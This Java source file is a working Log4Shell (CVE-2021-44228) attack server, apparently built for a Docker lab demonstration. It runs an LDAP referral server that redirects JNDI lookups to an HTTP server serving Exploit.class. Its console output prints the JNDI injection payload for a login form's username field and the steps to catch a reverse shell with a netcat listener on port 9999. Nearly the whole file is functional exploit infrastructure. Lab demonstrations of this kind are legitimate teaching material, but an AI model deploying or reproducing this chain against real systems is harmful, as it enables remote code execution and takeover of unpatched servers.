import com.sun.net.httpserver.HttpServer;
import com.sun.net.httpserver.HttpHandler;
import com.sun.net.httpserver.HttpExchange;

import java.io.*;
import java.net.*;
import java.nio.file.*;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;

/**
 * Combined attack infrastructure for Log4Shell (CVE-2021-44228) demonstration.
 * Starts an LDAP referral server and an HTTP file server.
 *
 * - LDAP (port 1389): responds to JNDI lookups with a reference to the HTTP server
 * - HTTP (port 8888): serves the compiled Exploit.class file
 */
public class AttackServer {

    private static final String CODEBASE = "http://attacker:8888/";
    private static final String CLASS_NAME = "Exploit";

    public static void main(String[] args) throws Exception {
        System.out.println();
        System.out.println("======================================================");
        System.out.println("  Log4Shell (CVE-2021-44228) - Attack Infrastructure");
        System.out.println("======================================================");
        System.out.println();

        startHttpServer(8888);
        startLdapServer(1389);

        System.out.println();
        System.out.println("======================================================");
        System.out.println("  Infrastructure ready!");
        System.out.println("======================================================");
        System.out.println();
        System.out.println("  [LDAP Server]   attacker:1389");
        System.out.println("  [HTTP Server]   attacker:8888");
        System.out.println("  [Reverse Shell] attacker:9999");
        System.out.println();
        System.out.println("  Payload for the login form username field:");
        System.out.println();
        System.out.println("    ${jndi:ldap://attacker:1389/a}");
        System.out.println();
        System.out.println("  Steps:");
        System.out.println("    1. Open a new terminal");
        System.out.println("    2. Run: docker exec -it attacker nc -lp 9999");
        System.out.println("    3. Open http://localhost:8080 in a browser");
        System.out.println("    4. Enter ${jndi:ldap://attacker:1389/a} as username");
        System.out.println("    5. Enter any password and click Sign In");
        System.out.println("    6. Check the terminal from step 2 for the shell");
        System.out.println();
        System.out.println("======================================================");
        System.out.println();

        // Keep main thread alive
        Thread.currentThread().join();
    }

    // ==================== HTTP File Server ====================

    static void startHttpServer(int port) throws Exception {
        HttpServer server = HttpServer.create(new InetSocketAddress(port), 0);
        server.createContext("/", new FileHandler("/opt/exploit"));
        server.setExecutor(null);
        server.start();
        System.out.println("[*] HTTP server started on port " + port);
    }

    static class FileHandler implements HttpHandler {
        private final String root;

        FileHandler(String root) {
            this.root = root;
        }

        @Override
        public void handle(HttpExchange exchange) throws IOException {
            String path = exchange.getRequestURI().getPath();
            String filename = path.startsWith("/") ? path.substring(1) : path;
            if (filename.isEmpty()) filename = "index.html";

            File file = new File(root, filename);
            System.out.println("[HTTP] " + exchange.getRemoteAddress() +
                " -> " + path + " (" + (file.exists() ? file.length() + " bytes" : "NOT FOUND") + ")");

            if (file.exists() && file.isFile()) {
                byte[] data = Files.readAllBytes(file.toPath());
                exchange.getResponseHeaders().set("Content-Type", "application/octet-stream");
                exchange.sendResponseHeaders(200, data.length);
                OutputStream os = exchange.getResponseBody();
                os.write(data);
                os.close();
            } else {
                exchange.sendResponseHeaders(404, -1);
            }
        }
    }

    // ==================== LDAP Referral Server ====================

    static void startLdapServer(int port) {
        Thread t = new Thread(() -> {
            try {
                ServerSocket ss = new ServerSocket(port);
                System.out.println("[*] LDAP server started on port " + port);
                System.out.println("[*] LDAP referral: " + CODEBASE + CLASS_NAME + ".class");
                while (true) {
                    Socket client = ss.accept();
                    Thread handler = new Thread(() -> handleLdapClient(client));
                    handler.setDaemon(true);
                    handler.start();
                }
            } catch (Exception e) {
                System.err.println("[LDAP] Failed to start: " + e.getMessage());
            }
        });
        t.setDaemon(true);
        t.start();
    }

    static void handleLdapClient(Socket client) {
        try {
            InputStream in = client.getInputStream();
            OutputStream out = client.getOutputStream();
            String addr = client.getRemoteSocketAddress().toString();
            System.out.println("[LDAP] Connection from " + addr);

            byte[] buf = new byte[4096];
            int len;
            while ((len = in.read(buf)) > 0) {
                byte[] data = new byte[len];
                System.arraycopy(buf, 0, data, 0, len);

                int[] parsed = parseLdapMessage(data);
                if (parsed == null) continue;
                int msgId = parsed[0];
                int opTag = parsed[1];

                if (opTag == 0x60) { // BindRequest
                    System.out.println("[LDAP] BindRequest (msgid=" + msgId + ")");
                    out.write(makeBindResponse(msgId));
                    out.flush();
                } else if (opTag == 0x63) { // SearchRequest
                    System.out.println("[LDAP] SearchRequest (msgid=" + msgId + ")");
                    System.out.println("[LDAP]   -> Redirecting to " + CODEBASE + CLASS_NAME + ".class");
                    out.write(makeSearchResultEntry(msgId));
                    out.write(makeSearchResultDone(msgId));
                    out.flush();
                } else if (opTag == 0x42) { // UnbindRequest
                    System.out.println("[LDAP] UnbindRequest (msgid=" + msgId + ")");
                    break;
                } else {
                    System.out.println("[LDAP] Unknown op 0x" +
                        Integer.toHexString(opTag) + " (msgid=" + msgId + ")");
                }
            }
        } catch (Exception e) {
            // Connection closed
        } finally {
            try { client.close(); } catch (Exception e) {}
            System.out.println("[LDAP] Connection closed");
        }
    }

    // ==================== LDAP Message Parsing ====================

    static int[] parseLdapMessage(byte[] data) {
        try {
            int pos = 0;
            if ((data[pos] & 0xFF) != 0x30) return null; // SEQUENCE
            pos++;
            int[] lr = parseBerLength(data, pos);
            pos = lr[1];

            if ((data[pos] & 0xFF) != 0x02) return null; // INTEGER (message ID)
            pos++;
            lr = parseBerLength(data, pos);
            int idLen = lr[0];
            pos = lr[1];

            int msgId = 0;
            for (int i = 0; i < idLen; i++) {
                msgId = (msgId << 8) | (data[pos + i] & 0xFF);
            }
            pos += idLen;

            int opTag = data[pos] & 0xFF;
            return new int[]{msgId, opTag};
        } catch (Exception e) {
            return null;
        }
    }

    static int[] parseBerLength(byte[] data, int pos) {
        int b = data[pos] & 0xFF;
        if (b < 0x80) {
            return new int[]{b, pos + 1};
        }
        int numBytes = b & 0x7F;
        int length = 0;
        for (int i = 0; i < numBytes; i++) {
            length = (length << 8) | (data[pos + 1 + i] & 0xFF);
        }
        return new int[]{length, pos + 1 + numBytes};
    }

    // ==================== LDAP Response Building ====================

    static byte[] makeBindResponse(int msgId) {
        byte[] resultCode = berTlv(0x0A, new byte[]{0}); // success
        byte[] matchedDn = berTlv(0x04, new byte[0]);
        byte[] diagnostic = berTlv(0x04, new byte[0]);
        byte[] bindResp = berTlv(0x61, concat(resultCode, matchedDn, diagnostic));
        return berTlv(0x30, concat(berInteger(msgId), bindResp));
    }

    static byte[] makeSearchResultEntry(int msgId) {
        byte[] dn = berTlv(0x04, "dc=example,dc=com");
        byte[] attrs = concat(
            encodeAttr("javaClassName", CLASS_NAME),
            encodeAttr("javaCodeBase", CODEBASE),
            encodeAttr("objectClass", "javaNamingReference"),
            encodeAttr("javaFactory", CLASS_NAME)
        );
        byte[] attrSeq = berTlv(0x30, attrs);
        byte[] entry = berTlv(0x64, concat(dn, attrSeq)); // APPLICATION 4
        return berTlv(0x30, concat(berInteger(msgId), entry));
    }

    static byte[] makeSearchResultDone(int msgId) {
        byte[] resultCode = berTlv(0x0A, new byte[]{0});
        byte[] matchedDn = berTlv(0x04, new byte[0]);
        byte[] diagnostic = berTlv(0x04, new byte[0]);
        byte[] done = berTlv(0x65, concat(resultCode, matchedDn, diagnostic)); // APPLICATION 5
        return berTlv(0x30, concat(berInteger(msgId), done));
    }

    // ==================== BER Encoding Utilities ====================

    static byte[] berLength(int length) {
        if (length < 0x80) return new byte[]{(byte) length};
        if (length < 0x100) return new byte[]{(byte) 0x81, (byte) length};
        if (length < 0x10000) return new byte[]{
            (byte) 0x82, (byte) ((length >> 8) & 0xFF), (byte) (length & 0xFF)};
        return new byte[]{
            (byte) 0x83, (byte) ((length >> 16) & 0xFF),
            (byte) ((length >> 8) & 0xFF), (byte) (length & 0xFF)};
    }

    static byte[] berTlv(int tag, byte[] value) {
        byte[] len = berLength(value.length);
        byte[] result = new byte[1 + len.length + value.length];
        result[0] = (byte) tag;
        System.arraycopy(len, 0, result, 1, len.length);
        System.arraycopy(value, 0, result, 1 + len.length, value.length);
        return result;
    }

    static byte[] berTlv(int tag, String value) {
        return berTlv(tag, value.getBytes(StandardCharsets.UTF_8));
    }

    static byte[] berInteger(int value) {
        if (value == 0) return berTlv(0x02, new byte[]{0});
        List<Byte> bytes = new ArrayList<>();
        int temp = value;
        while (temp > 0) {
            bytes.add(0, (byte) (temp & 0xFF));
            temp >>= 8;
        }
        if ((bytes.get(0) & 0x80) != 0) bytes.add(0, (byte) 0);
        byte[] result = new byte[bytes.size()];
        for (int i = 0; i < bytes.size(); i++) result[i] = bytes.get(i);
        return berTlv(0x02, result);
    }

    static byte[] encodeAttr(String name, String... values) {
        byte[] attrName = berTlv(0x04, name);
        byte[] vals = new byte[0];
        for (String v : values) {
            vals = concat(vals, berTlv(0x04, v));
        }
        byte[] attrSet = berTlv(0x31, vals);
        return berTlv(0x30, concat(attrName, attrSet));
    }

    static byte[] concat(byte[]... arrays) {
        int total = 0;
        for (byte[] a : arrays) total += a.length;
        byte[] result = new byte[total];
        int pos = 0;
        for (byte[] a : arrays) {
            System.arraycopy(a, 0, result, pos, a.length);
            pos += a.length;
        }
        return result;
    }
}
